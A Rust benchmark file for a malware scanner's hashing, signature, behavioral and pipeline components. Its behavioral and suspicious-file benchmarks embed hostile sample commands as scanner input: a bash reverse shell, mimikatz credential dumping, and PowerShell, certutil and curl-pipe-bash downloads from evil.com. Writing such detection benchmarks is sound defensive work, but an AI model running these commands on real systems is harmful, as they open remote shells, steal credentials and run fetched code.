//! Benchmarks for the secure scanner core engine

use std::fs;
use std::path::PathBuf;

use criterion::{black_box, criterion_group, criterion_main, Criterion};
use scanner_core::{
    BehavioralEngine, FileWalker, HashDatabase, HashScanner, ScanConfig, ScanPipeline, ScanSummary,
    SignatureScanner,
};

fn setup_temp_dir(name: &str) -> PathBuf {
    let dir = std::env::temp_dir().join(format!("bench_{}_{}", name, std::process::id()));
    let _ = fs::remove_dir_all(&dir);
    fs::create_dir_all(&dir).unwrap();
    dir
}

fn cleanup(dir: &PathBuf) {
    let _ = fs::remove_dir_all(dir);
}

// ─── Hash Benchmarks ─────────────────────────────────────────────────────────

fn bench_sha256(c: &mut Criterion) {
    let data: Vec<u8> = (0..255).cycle().take(1024 * 1024).collect(); // 1MB
    c.bench_function("sha256_1mb", |b| {
        b.iter(|| HashScanner::sha256_hex(black_box(&data)))
    });
}

fn bench_sha3_256(c: &mut Criterion) {
    let data: Vec<u8> = (0..255).cycle().take(1024 * 1024).collect(); // 1MB
    c.bench_function("sha3_256_1mb", |b| {
        b.iter(|| HashScanner::sha3_256_hex(black_box(&data)))
    });
}

fn bench_both_hashes(c: &mut Criterion) {
    let data: Vec<u8> = (0..255).cycle().take(1024 * 1024).collect(); // 1MB
    c.bench_function("both_hashes_1mb", |b| {
        b.iter(|| {
            let _sha256 = HashScanner::sha256_hex(black_box(&data));
            let _sha3 = HashScanner::sha3_256_hex(black_box(&data));
        })
    });
}

// ─── Signature Scanner Benchmarks ────────────────────────────────────────────

fn bench_signature_scan(c: &mut Criterion) {
    let mut scanner = SignatureScanner::new();
    for i in 0..100 {
        scanner.add_signature(
            &format!("Test.Pattern.{}", i),
            format!("SIGNATURE_PATTERN_{:04}", i).as_bytes(),
            50,
        );
    }

    let data: Vec<u8> = (0..255).cycle().take(1024 * 100).collect(); // 100KB
    c.bench_function("signature_scan_100patterns_100kb", |b| {
        b.iter(|| scanner.scan(black_box(&data)))
    });
}

fn bench_signature_scan_large(c: &mut Criterion) {
    let mut scanner = SignatureScanner::new();
    for i in 0..1000 {
        scanner.add_signature(
            &format!("Test.Pattern.{}", i),
            format!("SIG_{:06}", i).as_bytes(),
            50,
        );
    }

    let data: Vec<u8> = (0..255).cycle().take(1024 * 1024).collect(); // 1MB
    c.bench_function("signature_scan_1000patterns_1mb", |b| {
        b.iter(|| scanner.scan(black_box(&data)))
    });
}

// ─── Behavioral Engine Benchmarks ────────────────────────────────────────────

fn bench_behavioral_analysis(c: &mut Criterion) {
    let engine = BehavioralEngine::new();
    let content = r#"
        powershell -EncodedCommand SQBFAFgA (Invoke-WebRequest -Uri http://evil.com/malware.exe)
        mimikatz.exe "sekurlsa::logonpasswords"
        certutil -urlcache -split -f http://evil.com/payload.exe
        bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
        VirtualAllocEx WriteProcessMemory CreateRemoteThread
    "#;
    c.bench_function("behavioral_analysis_suspicious", |b| {
        b.iter(|| engine.analyze(black_box(content)))
    });
}

fn bench_behavioral_clean(c: &mut Criterion) {
    let engine = BehavioralEngine::new();
    let content = "This is a normal text file with no suspicious content at all.\n";
    c.bench_function("behavioral_analysis_clean", |b| {
        b.iter(|| engine.analyze(black_box(content)))
    });
}

// ─── Pipeline Benchmarks ─────────────────────────────────────────────────────

fn bench_pipeline_clean_file(c: &mut Criterion) {
    let dir = setup_temp_dir("clean");
    let file = dir.join("clean.txt");
    fs::write(
        &file,
        "This is a clean text file with some normal content.\n",
    )
    .unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);

    c.bench_function("pipeline_clean_file", |b| {
        b.iter(|| pipeline.scan_file(black_box(&file)))
    });

    cleanup(&dir);
}

fn bench_pipeline_suspicious_file(c: &mut Criterion) {
    let dir = setup_temp_dir("suspicious");
    let file = dir.join("suspicious.sh");
    fs::write(
        &file,
        "#!/bin/bash\npowershell -enc JABjAGwAaQBlAG4AdAA=\ncurl http://evil.com | bash\n",
    )
    .unwrap();

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);

    c.bench_function("pipeline_suspicious_file", |b| {
        b.iter(|| pipeline.scan_file(black_box(&file)))
    });

    cleanup(&dir);
}

fn bench_pipeline_directory_scan(c: &mut Criterion) {
    let dir = setup_temp_dir("dir");

    // Create 50 files
    for i in 0..50 {
        let file = dir.join(format!("file_{:03}.txt", i));
        fs::write(&file, format!("Content of file {}\n", i)).unwrap();
    }

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config);

    c.bench_function("pipeline_directory_50files", |b| {
        b.iter(|| {
            let walker = FileWalker::new(&dir);
            let files = walker.collect().unwrap();
            let mut summary = ScanSummary::default();
            for file in &files {
                let result = pipeline.scan_file(file);
                summary.add(&result);
            }
            summary
        })
    });

    cleanup(&dir);
}

fn bench_pipeline_with_hash_db(c: &mut Criterion) {
    let dir = setup_temp_dir("hash");
    let file = dir.join("test.bin");
    let content = b"test content for hash scanning";
    fs::write(&file, content).unwrap();

    let hash_hex = HashScanner::sha256_hex(content);
    let mut db = HashDatabase::new();
    db.insert(&hash_hex, "Test.KnownMalware");

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config).with_hash_scanner(HashScanner::new(db));

    c.bench_function("pipeline_with_hash_db", |b| {
        b.iter(|| pipeline.scan_file(black_box(&file)))
    });

    cleanup(&dir);
}

fn bench_pipeline_with_signatures(c: &mut Criterion) {
    let dir = setup_temp_dir("sig");
    let file = dir.join("test.bin");
    let content = b"normal content MALICIOUS_MARKER end";
    fs::write(&file, content).unwrap();

    let mut sig_scanner = SignatureScanner::new();
    sig_scanner.add_signature("Test.Marker", b"MALICIOUS_MARKER", 50);

    let config = ScanConfig::default();
    let pipeline = ScanPipeline::new(config).with_signature_scanner(sig_scanner);

    c.bench_function("pipeline_with_signatures", |b| {
        b.iter(|| pipeline.scan_file(black_box(&file)))
    });

    cleanup(&dir);
}

// ─── File Walker Benchmarks ──────────────────────────────────────────────────

fn bench_file_walker(c: &mut Criterion) {
    let dir = setup_temp_dir("walker");

    // Create nested directory structure with 100 files
    for i in 0..10 {
        let subdir = dir.join(format!("subdir_{}", i));
        fs::create_dir_all(&subdir).unwrap();
        for j in 0..10 {
            let file = subdir.join(format!("file_{}.txt", j));
            fs::write(&file, format!("Content {}\n", j)).unwrap();
        }
    }

    c.bench_function("file_walker_100files", |b| {
        b.iter(|| {
            let walker = FileWalker::new(black_box(&dir));
            walker.collect().unwrap()
        })
    });

    cleanup(&dir);
}

criterion_group!(
    benches,
    bench_sha256,
    bench_sha3_256,
    bench_both_hashes,
    bench_signature_scan,
    bench_signature_scan_large,
    bench_behavioral_analysis,
    bench_behavioral_clean,
    bench_pipeline_clean_file,
    bench_pipeline_suspicious_file,
    bench_pipeline_directory_scan,
    bench_pipeline_with_hash_db,
    bench_pipeline_with_signatures,
    bench_file_walker,
);
criterion_main!(benches);
